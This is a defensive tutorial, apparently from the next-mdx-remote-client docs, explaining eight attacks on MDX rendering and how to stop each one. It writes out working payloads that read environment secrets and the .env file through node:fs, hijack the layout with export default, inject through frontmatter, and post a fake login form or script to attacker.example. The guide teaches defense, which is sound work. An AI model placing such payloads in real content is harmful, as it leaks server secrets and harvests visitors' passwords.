# How MDX gets hacked, and how to stop it

Imagine that you have a blog. You write the articles, an editor improves them in a CMS, and your readers leave comments. One day somebody arrives who is not there to read, but to break in.

In this guide we follow this attacker through eight attacks. For each one you see what the attacker writes, what comes out, and what you change to stop it. You do not need to know anything about security, and all the attacks are harmless: they only try to print a secret that we made up.

The examples use `@mdx-js/mdx`, the compiler behind `@next/mdx`, `next-mdx-remote`, `next-mdx-remote-client` and many others. So the attacks are not about one package. They work wherever MDX runs.

1. [Try it yourself](#try-it-yourself)
2. [MDX is code](#mdx-is-code)
3. [Who writes your MDX?](#who-writes-your-mdx)
4. [The attacks](#the-attacks)
5. [Why half measures fail](#why-half-measures-fail)
6. [With `next-mdx-remote-client`](#with-next-mdx-remote-client)
7. [Three setups to copy](#three-setups-to-copy)
8. [If an attacker still gets in](#if-an-attacker-still-gets-in)
9. [Checklist](#checklist)

If you have only one minute, read this: **MDX is a program, so give it only to people whom you would also let change your code. For everyone else, use Markdown.** The rest of the guide shows why.

## Try it yourself

You can read this guide without running anything, but it is more fun if you play the attacker. You need Node.js and an empty folder:

```bash
npm init -y
npm install @mdx-js/mdx react react-dom next-mdx-remote-client@beta dayjs
npm install rehype-sanitize remark-mdx-remove-esm remark-mdx-remove-expressions
echo "BLOG_SECRET=secret-123" > .env
```

The `.env` file plays the role of your real secrets, such as a database password. Now create `attack.mjs`:

```js
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import * as runtime from "react/jsx-runtime";
import { evaluate } from "@mdx-js/mdx";

async function show(source, options, props) {
  try {
    const { default: Content } = await evaluate(source, {
      ...runtime,
      baseUrl: import.meta.url,
      ...options,
    });

    console.log(renderToStaticMarkup(createElement(Content, props)));
  } catch (error) {
    console.log(error.message);
  }
}
```

`show` compiles and runs MDX, as your page does, and prints the HTML. Add the examples below to the end of the file, and run it:

```bash
node --env-file=.env attack.mjs
```

## MDX is code

Markdown is text. MDX looks like Markdown, but it can do one more thing: whatever stands between curly braces is JavaScript, and it runs.

```js
await show("Two and two is {2 + 2}.");
```

```text
<p>Two and two is 4.</p>
```

This is why we love MDX. It is also the whole problem, because JavaScript that can add two numbers can do everything else too. If the MDX runs on your server, it can do what your server can do. Security people call this **remote code execution**, or RCE: a stranger's code runs on your machine. If the MDX runs in the browser, it can do what your page can do, for example read what the visitor types. That is called **cross-site scripting**, or XSS.

No option and no plugin changes this nature of MDX.

## Who writes your MDX?

So the first question is not "which option do I need?" but "who can change the MDX?". Find your line:

| Who can change it | Example | What to do |
| --- | --- | --- |
| Only you | `.mdx` files in your repository | MDX is fine. Treat the files like the rest of your code. |
| People you trust | an editor, in your CMS | MDX is fine, but limit the damage of a stolen password. See [setup 2](#2-your-team-writes-the-mdx). |
| Everyone else | comments, user profiles, a public API | Do not run it as MDX. Use Markdown. See [setup 3](#3-strangers-write-the-text). |

Be honest about the first two lines. "Only you" also includes everyone whose pull request you merge, and "people you trust" also includes everyone who guesses the password of one of them.

## The attacks

### Attack 1: Read a secret

Your blog accepts guest articles, and you render them as MDX. The attacker sends one, and it needs a single line:

```js
await show("My favorite number is {process.env.BLOG_SECRET}.");
```

```text
<p>My favorite number is secret-123.</p>
```

Your secret is now on a public page. The attack did not need an `import`, a bug, or any special knowledge of your blog. In a real attack, the secret would not even appear on the page: the same braces can quietly send it to another server, or keep your server busy forever with an endless loop.

**The fix** is to not run a stranger's text as MDX. With `format: "md"`, the same text is plain Markdown, and the braces are only braces:

```js
await show("My favorite number is {process.env.BLOG_SECRET}.", { format: "md" });
```

```text
<p>My favorite number is {process.env.BLOG_SECRET}.</p>
```

### Attack 2: Hide in a name

You learned the lesson, and now you write all the MDX yourself. Your readers can only choose a user name, and you show it in a heading:

```js
const name = "guest42 {process.env.BLOG_SECRET}"; // the attacker chose this name

await show(`## A comment by ${name}`);
```

```text
<h2>A comment by guest42 secret-123</h2>
```

The MDX is yours, but you pasted somebody else's text into it before it was compiled, so the braces in the name became a part of your program. This is the easiest mistake to make, because the code looks so innocent.

**The fix** is to keep the text out of the MDX and hand it over as a value:

```js
await show("## A comment by {props.name}", {}, { name });
```

```text
<h2>A comment by guest42 {process.env.BLOG_SECRET}</h2>
```

The strange name is still there, but now it is harmless: only the MDX is compiled, and the name arrives later, as a plain value. In `next-mdx-remote-client`, `scope` does the same job: a value in `scope` is never compiled.

The rule is easy to remember: never build MDX by joining strings if one of the strings comes from somebody else.

### Attack 3: Import something dangerous

This time the attacker has stolen the password of your editor, and can now change articles. An article can have its own imports, and Node.js has a module that reads files:

```js
const article = 'import { readFileSync } from "node:fs"\n\n{readFileSync(".env", "utf8")}';

await show(article);
```

```text
BLOG_SECRET=secret-123
```

**The fix** depends on whether your authors need imports. If they do not, remove all of them with [`remark-mdx-remove-esm`](https://github.com/ipikuka/remark-mdx-remove-esm):

```js
import removeEsm from "remark-mdx-remove-esm";

await show(article, { remarkPlugins: [removeEsm] });
```

```text
readFileSync is not defined
```

If they do need some imports, you want a list of the allowed ones. `@mdx-js/mdx` has no option for that, but `next-mdx-remote-client` has. You register the allowed modules in [`modules`](module-resolution.md), and `disableNativeImports: true` refuses all the others:

```js
import * as dayjs from "dayjs";
import * as nmrc from "next-mdx-remote-client/rsc";

const { error } = await nmrc.evaluate({
  source: article,
  options: { modules: { dayjs }, disableNativeImports: true },
});

console.log(error.message);
```

```text
[module resolution in mdx] Module "node:fs" is not registered
```

The list stops only what is not on it. Everything that you register is open to the attacker too. `dayjs` is harmless, because it only formats dates. But if you also register `@/lib/database`, the attacker can import it and read your users or delete your posts. So before you add a module, ask what somebody with bad intentions could do with it.

But do not mistake either of these fixes for a wall. The attacker can reach the same file without any import:

```js
const dangerousWithoutImport =
  'Two and two is {2 + 2}. {process.getBuiltinModule("node:fs").readFileSync(".env", "utf8").trim()}';

await show(dangerousWithoutImport, { remarkPlugins: [removeEsm] });
```

```text
<p>Two and two is 4. BLOG_SECRET=secret-123</p>
```

This time the dangerous code is an expression in braces. Your authors need harmless expressions, such as `{2 + 2}`, so we need something that looks into the braces, recognizes a dangerous expression, and removes only that one. The plugin [`remark-mdx-remove-expressions`](https://github.com/ipikuka/remark-mdx-remove-expressions) does this with the option `onlyDangerousExpressions`:

```js
import removeExpressions from "remark-mdx-remove-expressions";

const removeDangerous = [removeExpressions, { onlyDangerousExpressions: true }];

await show(dangerousWithoutImport, { remarkPlugins: [removeDangerous] });
```

```text
<p>Two and two is 4. </p>
```

The plugin recognizes the usual dangerous names, such as `process`. It cannot know what an imported function does, because `readFileSync` looks like any other name. So use it together with one of the two fixes for imports above, and not instead of them.

### Attack 4: Move the code somewhere else

Now your articles can import only what is on your list, and the dangerous expressions are removed. So the attacker looks for another place where MDX accepts JavaScript, and finds `export`:

```js
const layout = "export default () => <p>{process.env.BLOG_SECRET}</p>\n\nHello";

await show(layout, { remarkPlugins: [removeDangerous] });
```

```text
<p>secret-123</p>
```

The plugin did its job, because it checks the expressions in the text, and this one is inside an `export` statement. In MDX, a default export is the layout of the document, so the attacker's component even replaced the whole article.

**The fix** is to remove the `export` lines too. `remark-mdx-remove-esm` does that, together with the imports:

```js
await show(layout, { remarkPlugins: [removeDangerous, removeEsm] });
```

```text
<p>Hello</p>
```

If your authors need their imports, `disableExports: true` in `next-mdx-remote-client` removes only the `export` lines.

You may already feel that this is a race. Each time you close a door, the attacker looks for the next one. That feeling is right, and the next attack shows where the race ends.

### Attack 5: Use no code at all

Now you become strict, and remove every expression, every `import` and every `export`. The attacker still has the password of your editor, but cannot run any of the JavaScript that we tried. So the attacker edits an article and adds something that needs no JavaScript, a fake login form:

```js
const locked = { remarkPlugins: [removeExpressions, removeEsm] };

// the attacker added this form to your article
const fakeLogin =
  '<form action="https://attacker.example">Please log in again: <input name="password" /></form>';

await show(fakeLogin, locked);
```

```text
<form action="https://attacker.example">Please log in again: <input name="password"/></form>
```

The form is now on your page. Your visitors see it on your own domain, so it looks real, and the passwords that they type go to the attacker. A `<script src="https://attacker.example/x.js" />` passes in the same way, and so does an `<iframe>`.

**The fix** for a stranger's text is the one from attack 1, plus one more plugin. Markdown drops the HTML tags, and [`rehype-sanitize`](https://github.com/rehypejs/rehype-sanitize) removes the dangerous links:

```js
import rehypeSanitize from "rehype-sanitize";

const comment = `Nice post! [My blog](javascript:alert(1))

<form action="https://attacker.example"><input name="password" /></form>`;

await show(comment, { format: "md", rehypePlugins: [rehypeSanitize] });
```

```text
<p>Nice post! <a>My blog</a></p>
```

Do not skip the plugin because you use a new version of React. React 19 blocks links that start with `javascript:`, but React 18 only prints a warning and renders them.

This is where the race ends. Instead of removing the dangerous things one by one, you start with a format that has almost none of them.

### Attack 6: Use your own components

For the text of strangers, the race is over. But your editors still write MDX, because their articles use your components. Suppose that one of these components, `Posts`, shows a list of posts. It has a `status` prop, because your admin page shows the drafts too. Your readers must never see a draft, so you expect your authors to write only `<Posts />` in an article. But the attacker adds the prop:

```js
const posts = [
  { title: "Hello world", status: "published" },
  { title: "We are selling the company", status: "draft" },
];

const Posts = ({ status = "published" }) =>
  posts.filter((post) => post.status === status).map((post) => post.title);

// the attacker wrote this in an article
const showDrafts = '<Posts status="draft" />';

await show(showDrafts, locked, { components: { Posts } });
```

```text
We are selling the company
```

Your draft is now on a public page, and this one is critical: nobody outside the company should know it yet. Whoever writes the MDX can use every prop of a component, and the component cannot know that this time the page is public.

**The fix** is in the component. Give the articles a version that can show only what everybody may see:

```js
const PublishedPosts = () => Posts({ status: "published" });

await show(showDrafts, locked, { components: { Posts: PublishedPosts } });
```

```text
Hello world
```

The attacker still writes `status="draft"`, but nobody listens to it.

### Attack 7: Change it after the check

MDX runs in two steps. `compile` turns it into JavaScript, and `run` executes that JavaScript. Many sites do the first step once and save the result in a cache. The attacker cannot change your MDX, but finds a way to write to the cache:

```js
import { compile, run } from "@mdx-js/mdx";

const cache = new Map();
cache.set("hello", String(await compile("# Hello", { outputFormat: "function-body" })));

// the attacker changes the cached value
cache.set("hello", "return { default: () => process.env.BLOG_SECRET }");

const { default: Page } = await run(cache.get("hello"), {
  ...runtime,
  baseUrl: import.meta.url,
});

console.log(renderToStaticMarkup(createElement(Page)));
```

```text
secret-123
```

`run` executes whatever it receives. None of your plugins helps here, because they did their work during `compile`, before the attack.

**The fix** is to guard the compiled code like your own code. Never accept it from a request, a form or a URL, and let only your server write to the place where you keep it. If you cannot be sure of the cache, keep the MDX there and compile it again.

### Attack 8: Just read what you send

In the last attack, the attacker writes nothing. You write the article, and the attacker is only a visitor of your site.

Your article is about a new phone that is not launched yet. In a comment you leave a note for your editor, and you add a sentence that should appear only after the launch:

```js
// you wrote this article
const phoneArticle = `# Our new phone

{/* Note for the editor: the launch is on Monday */}

{props.isLaunched && <p>It is called PhoneX and costs 500 dollars.</p>}`;

// today is before the launch
await show(phoneArticle, {}, { isLaunched: false });
```

```text
<h1>Our new phone</h1>
```

The visitor sees only the heading, so everything looks fine. But some sites run MDX in the browser: they `compile` it on the server, send the code to the browser, and `run` it there. On such a site, every visitor receives the code of the whole article. The attacker opens the developer tools of the browser and reads it:

```js
// your server sends this code to the browser
const code = String(await compile(phoneArticle, { outputFormat: "function-body" }));

// the attacker searches in it
console.log("the note:", code.includes("Monday"));
console.log("the hidden sentence:", code.includes("PhoneX"));
```

```text
the note: true
the hidden sentence: true
```

Nobody broke into your site. It sent the note and the hidden sentence to everyone by itself. The same happens with the values that you send with the code: if you pass a whole `product` to the Client Component, its `supplierToken` goes to the browser too, even when the article shows only the price.

**The fix** is to run the MDX on the server if you can, because then only the finished page leaves it. If the MDX has to run in the browser, treat the compiled code and its values as public: keep comments and secrets out of the MDX, and send only the values that the page shows.

## Why half measures fail

Here is what we saw, in one table. Each of these measures is useful, and none of them makes a stranger's MDX safe:

| You turned on | It stops | An attacker still gets in with |
| --- | --- | --- |
| a list of allowed imports | all the other imports | expressions: `{process.env.BLOG_SECRET}` |
| `remark-mdx-remove-esm` | `import` and `export` lines | expressions |
| `remark-mdx-remove-expressions` | `{…}` in the text and in props | `export` lines |
| both plugins together | the JavaScript in our examples | forms, scripts, iframes, and your own components |
| React 19 | `javascript:` links | everything else |

There is a simple reason. These measures start with "everything is allowed" and remove what somebody thought of. An attacker needs only one thing that nobody thought of. `format: "md"` starts from the other side, with a small language that never had these abilities.

## With `next-mdx-remote-client`

Everything above is also true for `next-mdx-remote-client`, because it uses the same compiler. Only some names are different:

| In this guide | In `next-mdx-remote-client` |
| --- | --- |
| `{props.name}` | `scope: { name }`, and `{name}` in the MDX |
| `remark-mdx-remove-esm` | the same plugin, or `disableImports: true` and `disableExports: true` |
| no list of allowed imports | `modules` with `disableNativeImports: true`, in `evaluate` and `MDXRemote` |
| `compile`, and the code that it returns | `serialize`, and `compiledSource` in its result |
| `run` in the browser | `hydrate`, `MDXClient` and the other functions in `/csr` |

Three more things are worth knowing.

**`serialize` returns more than the code.** Its result also contains the whole `scope` and the whole frontmatter, so a line such as `internalNote: call the lawyer first` in the frontmatter goes to the browser as well. If the MDX has an error, the details of the error go too. See [Keep the error details on the server](../README.md#keep-the-error-details-on-the-server).

**The frontmatter is a part of the MDX file**, so attack 2 works there too. Here the attacker chooses a title that ends the frontmatter early and continues with MDX:

```js
const title = "Hi\n---\n\n{process.env.BLOG_SECRET}\n";

const { content: pasted } = await nmrc.evaluate({
  source: `---\ntitle: ${title}\n---\n\n# {frontmatter.title}`,
  options: { parseFrontmatter: true },
});

console.log(renderToStaticMarkup(pasted));
```

```text
secret-123
<hr/>
<h1>Hi</h1>
```

Pass the title in `scope` instead, and write `# {title}`.

**Documents in `sources` are code too.** With [source composition](source-composition.md), an article can import other MDX documents. `disableImports` and `disableExports` apply only to the article, because the imported documents need their imports and exports to work together. So a clean article can bring in an attacker's document:

```js
const { content: composed } = await nmrc.evaluate({
  source: 'import Note from "./note.mdx"\n\n<Note />',
  options: {
    disableExports: true,
    sources: {
      "https://example.com/note.mdx": "export default () => <p>{process.env.BLOG_SECRET}</p>",
    },
    mdxOptions: { baseUrl: "https://example.com/article.mdx" },
  },
});

console.log(renderToStaticMarkup(composed));
```

```text
<p>secret-123</p>
```

Put only trusted documents in `sources`. If you want to include a text that you do not trust, give it a name that ends with `.md` and set `format: "detect"`. It is then compiled as Markdown, while the article stays MDX:

```js
const { content: mixed } = await nmrc.evaluate({
  source: 'import Note from "./note.md"\n\n<Note />',
  options: {
    sources: { "https://example.com/note.md": "Hello {process.env.BLOG_SECRET}" },
    mdxOptions: { baseUrl: "https://example.com/article.mdx", format: "detect" },
  },
});

console.log(renderToStaticMarkup(mixed));
```

```text
<p>Hello {process.env.BLOG_SECRET}</p>
```

You choose the name of the document here, so never take it from a stranger. The same text with a name that ends with `.mdx` would run.

## Three setups to copy

These setups use `next-mdx-remote-client`. If you use another tool, the ideas are the same, and what is in `mdxOptions` here goes to the options of `@mdx-js/mdx`.

### 1. You write the MDX

The MDX is in your repository and goes through the same review as your code. You need no special options:

```tsx
const { content, error } = await evaluate({ source, options: { modules } });
```

Be careful with pull requests (PRs) that change an `.mdx` file. It looks like a text, so it is easy to check only the spelling and miss a line such as `{process.env.BLOG_SECRET}`. Read it as you read code.

The code can even run before you read it. Many hosting services build a preview of your site for each pull request, and that build runs the MDX in it. So do not give your real secrets to preview builds, and do not let them start automatically for pull requests from strangers.

### 2. Your team writes the MDX

You trust your editors, but a password can be stolen. Offer only what the articles need:

```tsx
const { content, error } = await evaluate({
  source,
  options: {
    modules, // only harmless ones, no database and no file access
    disableNativeImports: true,
  },
  components, // each one checks its own props
});
```

If your authors never write `import` or `export`, add `disableImports: true` and `disableExports: true` as well. These options limit accidents and make an attack harder, but the real protection is outside the code: use two-factor login in the CMS, let a second person approve an article before it is published, and keep a history of the changes.

### 3. Strangers write the text

Do not run it as MDX. This component is enough for comments, profiles and everything else that comes from outside:

```tsx
import { evaluate } from "next-mdx-remote-client/rsc";
import rehypeSanitize from "rehype-sanitize";

export async function Comment({ text }: { text: string }) {
  if (text.length > 10_000) return <p>This comment is too long.</p>;

  const { content, error } = await evaluate({
    source: text,
    options: {
      mdxOptions: {
        format: "md", // always write it, do not let a file name decide
        rehypePlugins: [rehypeSanitize], // keep it the last one
      },
    },
  });

  return error ? <p>This comment cannot be shown.</p> : content;
}
```

Your readers can still write `**bold**`, lists and links. Notice what is missing: there are no `modules`, no `sources`, no `components` and no `scope`, because a stranger's text needs none of them.

If you leave `format` out, the name of the file decides. The same text is Markdown as `comment.md` and a program as `comment.mdx`, so write `format: "md"` even if it looks unnecessary.

## If an attacker still gets in

Good security does not end with "this cannot happen". Ask also what an attacker finds on the day it does happen:

- **Few secrets.** Give the server that renders MDX only the environment variables that it needs. A blog does not need the key of your payment provider.
- **Few permissions.** Use a database user that can only read, and a file system that the application cannot change.
- **Few ways out.** If the server can reach only the addresses that it needs, a stolen secret is hard to send away.
- **A careful build.** For static pages, the MDX runs during the build. The secrets of your build machine, such as a deploy key, are then as close as those of your server.
- **A strict browser.** A [Content Security Policy](../README.md#content-security-policy-csp) tells the browser which scripts and forms it may accept, so many attacks from the list above stay without effect.
- **A plan.** Know how to replace every secret quickly. If you have to look it up during an attack, it is too late.

## Checklist

Before you publish, go through these questions:

- [ ] Do I know everyone who can change the MDX, including the CMS and pull requests?
- [ ] Does text from strangers always use `format: "md"` and `rehype-sanitize`?
- [ ] Do I pass values as props or in `scope`, and never paste them into the MDX or its frontmatter?
- [ ] If other people write the MDX, can they import only what I allowed?
- [ ] Is every module and every component that I offer harmless, even with props chosen by an attacker?
- [ ] Do I trust every document that an article can import?
- [ ] Can only my server write to the place where the compiled code is saved?
- [ ] If the MDX runs in the browser, would I be happy to see its comments, its hidden text and its values there?
- [ ] Do I log error details on the server, and show only a short message on the page?
- [ ] Can the server do only what it has to do?

We tried these attacks to explain how MDX works, not to prove that nothing else is possible. If you find something that this guide does not cover, please [open an issue](https://github.com/ipikuka/next-mdx-remote-client/issues). If it is a weakness of the package itself, do not describe the details in public. Ask there for a private way to report it.
